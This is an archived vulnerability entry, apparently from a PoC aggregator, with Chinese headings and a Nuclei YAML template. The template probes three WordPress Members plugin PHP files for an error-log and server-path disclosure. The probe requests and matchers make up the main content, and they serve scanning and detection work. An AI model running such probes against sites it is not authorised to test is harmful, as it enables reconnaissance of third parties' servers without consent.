---
title: 'wp-members-error-log-disclosure: WordPress Members / Membership & User Role Editor Plugin - Error Log Disclosure'
cve: ''
severity: 低危
type: ''
vendor: developer
product: WordPress
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-members-error-log-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/VyV_Kr0Ngms__6ZuBNUmiX9h42RkkMJGPzn4gOCLYwNMOrTQHT-kZvW37pcQVwnroSJY_2zc7mcs2ftYfwb0AfveRwnp3BWT5f1PEOhpK9B99YlVo_jD4KDWjEQfHPAo45F02zRFtTqfWKFLQ8DRK-se
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-members-log-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-members-membership-and-user-role-editor-plugin-error-log-disclosure_28354
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-members-error-log-disclosure.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20301790304
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
---

# wp-members-error-log-disclosure: WordPress Members / Membership & User Role Editor Plugin - Error Log Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VyV_Kr0Ngms__6ZuBNUmiX9h42RkkMJGPzn4gOCLYwNMOrTQHT-kZvW37pcQVwnroSJY_2zc7mcs2ftYfwb0AfveRwnp3BWT5f1PEOhpK9B99YlVo_jD4KDWjEQfHPAo45F02zRFtTqfWKFLQ8DRK-se) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Members plugin is vulnerable to error log disclosure via direct access to plugin files.

## PoC

```yaml
id: wp-members-error-log-disclosure

info:
  name: WordPress Members / Membership & User Role Editor Plugin - Error Log Disclosure
  author: ritikchaddha
  severity: low
  description: |
    WordPress Members plugin is vulnerable to error log disclosure via direct access to plugin files.
  reference:
    - https://wordpress.org/plugins/members/
  metadata:
    verified: true
    max-request: 3
    vendor: developer
    product: members
    framework: wordpress
    fofa-query: body="/wp-content/plugins/members/"
  tags: wp,wordpress,wp-plugin,fpd,members,exposure,error-log,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/members/admin/class-role-edit.php"
      - "{{BaseURL}}/wp-content/plugins/members/admin/class-role-new.php"
      - "{{BaseURL}}/wp-content/plugins/members/inc/class-role.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "wp-db")'
          - 'contains_any(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:","failed to open stream")'
        condition: and
# digest: 4a0a00473045022100d9850dca73ff903e469decd4fa253fa39103d8a391b589bbb45c8a20558a94b9022070f3724a98df1156bef5cc163b638115a4e53fd8c6e0a605e25c30d45de3ad58:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-members-error-log-disclosure-wordpress-members-membership-user-role-editor-plugin-error.yaml`](../../pocs/2026/2026_wp-members-error-log-disclosure-wordpress-members-membership-user-role-editor-plugin-error.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-members-error-log-disclosure.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-members-log-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-members-membership-and-user-role-editor-plugin-error-log-disclosure_28354
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-members-error-log-disclosure.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20301790304
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
